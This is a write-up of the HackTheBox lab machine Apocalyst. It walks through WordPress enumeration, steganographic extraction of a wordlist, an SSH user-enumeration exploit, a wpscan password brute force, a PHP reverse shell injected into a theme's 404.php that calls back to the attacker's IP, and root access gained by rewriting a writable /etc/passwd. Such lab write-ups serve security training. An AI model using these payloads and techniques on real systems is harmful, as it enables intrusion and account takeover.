---
title: 'Apocalyst HackTheBox Writeup: WordPress, Steganography and RCE'
description: >-
  Apocalyst HackTheBox Medium Linux machine writeup covering Wordpress
  Enumeration, Image Stego Challenge - Steghide, Information Leakage - User
  Enumeration, WordPress Exploitation - Theme Editor (RCE),
icon: linux
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: false
  actions:
    visible: true
  anchors:
    visible: true
tags:
  - ctf-writeup
  - hackthebox
  - hackthebox-machine
  - linux
  - medium
  - apocalyst
  - wordpress-enumeration
  - image-stego-challenge-steghide
  - information-leakage-user-enumeration
  - wordpress-exploitation-theme-editor-rce
  - penetration-testing
  - privilege-escalation
---

# Apocalyst HackTheBox Writeup: WordPress, Steganography and RCE

{% embed url="https://app.hackthebox.com/machines/Apocalyst" %}

{% hint style="warning" %}
**Skills:**

* Wordpress Enumeration
* Image Stego Challenge - Steghide
* Information Leakage - User Enumeration
* WordPress Exploitation - Theme Editor (RCE)
* Abusing misconfigured permissions (Privilege Escalation)
{% endhint %}

## Reconnaissance

**Workspace Setup:**

Set up the workspace by creating three folders to store important content, exploits, and Nmap reconnaissance results.

<figure><img src="../../.gitbook/assets/image (733).png" alt="" width="563"><figcaption></figcaption></figure>

**VPN Connectivity Check**

Check VPN connectivity to ensure stable communication with the target machine.

<figure><img src="../../.gitbook/assets/{367CF993-72FC-4986-8BB6-3B2937652F18}.png" alt="" width="563"><figcaption></figcaption></figure>

**Open Port Discovery with Nmap:**

Enumerate open ports and export the results to the "allPorts" file in the Nmap directory:

```bash
nmap -p- --open -sS -n -Pn --min-rate 5000 -vvv 10.10.10.46 -oG allPorts
```

<figure><img src="../../.gitbook/assets/{F9915EF7-8035-4E33-B74A-CB36AFD5C134}.png" alt=""><figcaption></figcaption></figure>

**Port version scan with Nmap (22.80):**

Use Nmap to scan service versions and save the output in the "targeted" file:

```bash
nmap -sCV -p22,80 10.10.10.46 -oN targeted
```

<figure><img src="../../.gitbook/assets/{5A48FAC1-5D34-4DA8-B799-EAD43A7BC13E}.png" alt=""><figcaption></figcaption></figure>

We detect a WordPress site, but the domain resolution is incorrectly configured.

<figure><img src="../../.gitbook/assets/{0B9FBD72-CF59-4841-98E5-C4F4F64C36FB}.png" alt=""><figcaption></figcaption></figure>

We add the following entry to _/etc/hosts_:

<figure><img src="../../.gitbook/assets/image (734).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/image (735).png" alt="" width="563"><figcaption></figcaption></figure>

## **Exploration of the WordPress site**

<figure><img src="../../.gitbook/assets/{736E53A1-C4FE-4F12-B449-75353059F74A}.png" alt=""><figcaption></figcaption></figure>

#### **Identify a valid user**

We find a valid user: **falaraki**.

<figure><img src="../../.gitbook/assets/image (736).png" alt="" width="563"><figcaption></figcaption></figure>

#### **SSH Exploitation**

Since the version of SSH is outdated, we can use an exploit to validate the user on the system:

```bash
searchsploit -m linux/remote/45939.py
```

<figure><img src="../../.gitbook/assets/image (737).png" alt=""><figcaption></figcaption></figure>

Validate that the user exists:

```bash
python2 ssh_enumeration.py 10.10.10.46 falaraki 2>/dev/null
```

<figure><img src="../../.gitbook/assets/{1DEDC8FE-B243-4765-A9CD-7F75A7C767E8}.png" alt=""><figcaption></figcaption></figure>

#### So for wordpress:

<figure><img src="../../.gitbook/assets/image (738).png" alt=""><figcaption></figcaption></figure>

### **WordPress Listing**

We use _wfuzz_ to search for interesting directories:

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt --hc=404 -t 200 -L
```
{% endcode %}

This scan detects several pages returning a 301 code, redirecting to an image.

<figure><img src="../../.gitbook/assets/image (740).png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{428DB325-60F6-4B0E-889D-35A3CF4E9C4B}.png" alt=""><figcaption></figcaption></figure>

We then filter by the length of the text (157):

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ --hh=157 -w /usr/share/SecLists/Discovery/Web-Content/directory-list-2.3-medium.txt --hc=404 -t 200 -L
```
{% endcode %}

No interesting results.

<figure><img src="../../.gitbook/assets/{A38C8B07-0498-402A-83EB-16FDC60D6437}.png" alt=""><figcaption></figcaption></figure>

### **Personalized Dictionary Creation - CEWL** <a href="#custom-dictionary" id="custom-dictionary"></a>

We generate a dictionary based on the website:

<figure><img src="../../.gitbook/assets/{C1D4EFF5-7B22-4E8C-9FF9-454BCB5E398C}.png" alt=""><figcaption></figcaption></figure>

Use **Cewl** to generate a dictionary based on the website:

```bash
cewl -w list.txt http://apocalyst.htb/
```

<figure><img src="../../.gitbook/assets/{9F74D61D-0E49-42C9-9A0A-3B87BF41CE3E}.png" alt=""><figcaption></figcaption></figure>

New recognition with _wfuzz_:

{% code overflow="wrap" %}
```bash
wfuzz -u http://apocalyst.htb/FUZZ -w list.txt --hh=157 --hc=404 -t 200 -L
```
{% endcode %}

We find the **`Rightiousness`** directory.

<figure><img src="../../.gitbook/assets/{BCB6626A-F81D-464C-913C-C35579D2DF81}.png" alt=""><figcaption></figcaption></figure>

### **Steganography analysis with Steghide**

We save the image and analyze it:

1. Checking if the image contains hidden data:

<figure><img src="../../.gitbook/assets/{BF3E2B46-EBEB-41D5-AB60-F14D12C229A1}.png" alt=""><figcaption></figcaption></figure>

Checking if the image contains hidden data:

```bash
steghide info image.jpg
```

<figure><img src="../../.gitbook/assets/{B61AC2D5-D35E-4808-9E7E-C44BA34BA105}.png" alt="" width="563"><figcaption></figcaption></figure>

Extraction of hidden data:

```bash
steghide extract -sf image.jpg
```

<figure><img src="../../.gitbook/assets/{1ED250B8-3960-43F4-A11F-9FCC21581E8B}.png" alt="" width="563"><figcaption></figcaption></figure>

A _list.txt_ file containing words is generated

<figure><img src="../../.gitbook/assets/{B33AD389-288C-4D38-BE1A-D89F3AD8F0ED}.png" alt=""><figcaption></figcaption></figure>

### **Brute force attack on WordPress**

<table data-full-width="false"><thead><tr><th data-type="content-ref"></th></tr></thead><tbody><tr><td><a href="/broken/pages/JBWVvRSoFVQP1bVdqzN5">Broken link</a></td></tr></tbody></table>

<figure><img src="../../.gitbook/assets/{D6600E64-F085-4894-90B6-1555244867E6}.png" alt=""><figcaption></figcaption></figure>

We launch a brute-force attack with _wpscan_, exploiting _xmlrpc.php_ which is active:

```bash
wpscan --url http://apocalyst.htb -U falaraki -P list.txt
```

We find **falaraki**'s password: **Transclisiation**.

<figure><img src="../../.gitbook/assets/{04411861-90BF-4F1C-A54A-0A03A3DC48BF}.png" alt=""><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{E4E8EE06-2FC9-4BBA-B81F-13A52FC03472}.png" alt=""><figcaption></figcaption></figure>

### **WordPress Exploitation - Remote Code Execution (RCE)**

<figure><img src="../../.gitbook/assets/{C6CEFE52-1E03-4C72-9C22-8A7FBFFED8AD}.png" alt=""><figcaption></figcaption></figure>

We modify the _404.php_ file and inject a reverse shell into it:

```php
<?php
system("bash -c 'bash -i >& /dev/tcp/10.10.14.50/443 0>&1'")
?>
```

Listening on port 443:

```bash
nc -nvlp 443
```

<figure><img src="../../.gitbook/assets/{B4364371-95D3-4E1C-874E-F6752D49D1B2}.png" alt=""><figcaption></figcaption></figure>

Executing the shell via _curl_:

```bash
curl -s -X GET "http://apocalyst.htb/?p=404.php"
```

<figure><img src="../../.gitbook/assets/{34B5F0C0-0745-4EF0-B5B8-A7C59C7746AB}.png" alt=""><figcaption></figcaption></figure>

#### Improved shell session:

```bash
script /dev/null -c bash
# Ctrl+Z

stty raw -echo; fg
reset xterm
export TERM=xterm
export SHELL=bash
stty rows 44 columns 184
```

### Flag user.txt :)

<figure><img src="../../.gitbook/assets/{3ED8C5CC-DB9E-41DF-89DD-CCCB457B9041}.png" alt="" width="563"><figcaption></figcaption></figure>

## **Privilege Escalation**

### **Permission Management (`/etc/passwd`)**

```bash
find / -writable 2>/dev/null | grep -vE "/dev|tmp|var|run|lib|proc|sys"
```

We see that _/etc/passwd_ is editable.

<figure><img src="../../.gitbook/assets/{6B243335-2F12-422D-8B64-634021F6159E}.png" alt=""><figcaption></figcaption></figure>

Creating an encrypted password with OpenSSL:

```
openssl passwd -1 -salt WylYIBz9 jordan
```

<figure><img src="../../.gitbook/assets/{D6C0C74F-44A5-44F3-95CF-D03CB57B6963}.png" alt=""><figcaption></figcaption></figure>

Which generates:

* $1$WylYIBz9$3sZ.Aikcts/jZIpgmvnck/

We replace the root line in _/etc/passwd_ with our hash.

<figure><img src="../../.gitbook/assets/{D16226D7-C948-44FF-96C4-3E65C749C68D}.png" alt=""><figcaption></figcaption></figure>

Login as root:

<figure><img src="../../.gitbook/assets/{093F76F7-EBA7-48AC-821A-B6C057385FF0}.png" alt=""><figcaption></figcaption></figure>

### Flag root.txt :)

<figure><img src="../../.gitbook/assets/{4AED9304-1390-41EC-987B-04B55CE51A4C}.png" alt="" width="545"><figcaption></figcaption></figure>

<figure><img src="../../.gitbook/assets/{7D75D75E-C048-45C5-A8E3-D4FFF5D61652}.png" alt="" width="517"><figcaption></figcaption></figure>
